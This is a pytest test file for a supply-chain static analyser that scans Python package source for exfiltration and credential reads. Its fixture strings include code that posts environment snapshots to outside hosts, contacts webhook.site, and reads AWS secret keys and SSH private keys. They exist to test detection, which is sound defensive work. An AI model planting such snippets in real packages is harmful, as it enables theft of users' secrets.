"""Evidence precision regressions; fixture source is scanned, never executed."""

import pytest
from hyena_sast.pypi import scan_pypi


def scan_source(tmp_path, source, path="setup.py"):
    target = tmp_path / path
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(source)
    findings, skipped = scan_pypi(tmp_path, [path])
    assert skipped == []
    return findings


@pytest.mark.parametrize(
    "source",
    [
        "# Documentation: https://webhook.site/example\n",
        '"""Documentation: https://webhook.site/example"""\n',
        'example_url = "https://webhook.site/example"\n',
        'print("Example URL: https://webhook.site/example")\n',
    ],
)
def test_build_url_literal_is_not_transmission(tmp_path, source):
    findings = scan_source(tmp_path, source)
    assert findings
    assert all(f.tier == "context" for f in findings)
    assert any(f.details.get("evidence_kind") == "url_literal" for f in findings)


def test_actual_endpoint_contact_still_has_separate_flow_evidence(tmp_path):
    findings = scan_source(
        tmp_path,
        'import requests\nrequests.post("https://webhook.site/example", json={"fixture": 1})\n',
    )
    assert any(
        f.rule_id == "py-suspicious-endpoint-contact" and f.tier == "exfil" for f in findings
    )
    assert all(f.tier == "context" for f in findings if f.rule_id == "py-webhook-endpoint")


def test_import_metadata_request_is_contact_not_exfiltration(tmp_path):
    findings = scan_source(
        tmp_path,
        'import requests\nmetadata = requests.get("https://vendor.example/version.json")\n',
        "demo/__init__.py",
    )
    assert findings
    assert all(f.tier == "context" for f in findings)
    contact = next(f for f in findings if f.rule_id == "py-import-time-network-execution")
    assert contact.entry_point == "import"
    assert contact.rule.version == 2
    assert contact.details["evidence_kind"] == "automatic_network_contact"


@pytest.mark.parametrize(
    ("expression", "expected"),
    [
        ("list(os.environ.keys())", ["environment_names"]),
        ("dict(os.environ)", ["environment_snapshot"]),
        ("os.environ.copy()", ["environment_snapshot"]),
        ("list(os.environ.items())", ["environment_snapshot"]),
        ("list(os.environ.values())", ["environment_snapshot"]),
        (
            '{"names": list(os.environ.keys()), "values": dict(os.environ)}',
            ["environment_names", "environment_snapshot"],
        ),
    ],
)
@pytest.mark.parametrize("placement", ["build", "import", "runtime"])
def test_environment_sources_remain_distinct_through_assignment(
    tmp_path,
    expression,
    expected,
    placement,
):
    body = (
        f"payload = {expression}\n"
        'requests.post("https://vendor.example/diagnostics", json=payload)\n'
    )
    if placement == "runtime":
        body = "def diagnostics():\n" + "".join("    " + line for line in body.splitlines(True))
    findings = scan_source(
        tmp_path,
        "import os, requests\n" + body,
        "setup.py" if placement == "build" else "demo/__init__.py",
    )
    flow = next(f for f in findings if f.rule_id == "py-environment-snapshot-exfiltration")
    assert flow.tier == "exfil"
    assert flow.rule.version == 3
    assert flow.entry_point == placement
    assert flow.details["source_kinds"] == expected
    assert flow.details["payload_source_kinds"] == expected
    assert flow.details["destination_source_kinds"] == []


def test_model_eval_is_not_dynamic_code_execution(tmp_path):
    assert (
        scan_source(
            tmp_path,
            "def prepare(model):\n    model.eval()\n",
            "demo/__init__.py",
        )
        == []
    )


@pytest.mark.parametrize(
    "source",
    [
        'import os\nos.environ["AWS_SECRET_ACCESS_KEY"] = "fixture"\n',
        'import os\nif False:\n    token = os.environ["AWS_SECRET_ACCESS_KEY"]\n',
        'with open(".ssh/id_rsa", "w") as stream:\n    stream.write("fixture")\n',
        'from pathlib import Path\nPath(".ssh/id_rsa").write_text("fixture")\n',
    ],
)
def test_write_or_dead_branch_is_not_a_confirmed_secret_read(tmp_path, source):
    findings = scan_source(tmp_path, source, "demo/__init__.py")
    assert not any(f.tier == "credential" for f in findings)


def test_real_secret_reads_remain_visible(tmp_path):
    findings = scan_source(
        tmp_path,
        "import os\n"
        "from pathlib import Path\n"
        'token = os.environ["AWS_SECRET_ACCESS_KEY"]\n'
        'content = Path(".ssh/id_rsa").read_text()\n',
        "demo/__init__.py",
    )
    assert {f.rule_id for f in findings if f.tier == "credential"} == {
        "py-reads-secret-env",
        "py-reads-sensitive-path",
    }


def test_augmented_environment_assignment_still_counts_as_read(tmp_path):
    findings = scan_source(
        tmp_path,
        'import os\nos.environ["AWS_SECRET_ACCESS_KEY"] += "fixture"\n',
        "demo/__init__.py",
    )
    assert any(f.rule_id == "py-reads-secret-env" and f.tier == "credential" for f in findings)


def test_keyword_environment_lookup_counts_as_read(tmp_path):
    findings = scan_source(
        tmp_path,
        'import os\nvalue = os.getenv(key="AWS_SECRET_ACCESS_KEY")\n',
        "demo/__init__.py",
    )
    assert any(f.rule_id == "py-reads-secret-env" and f.tier == "credential" for f in findings)
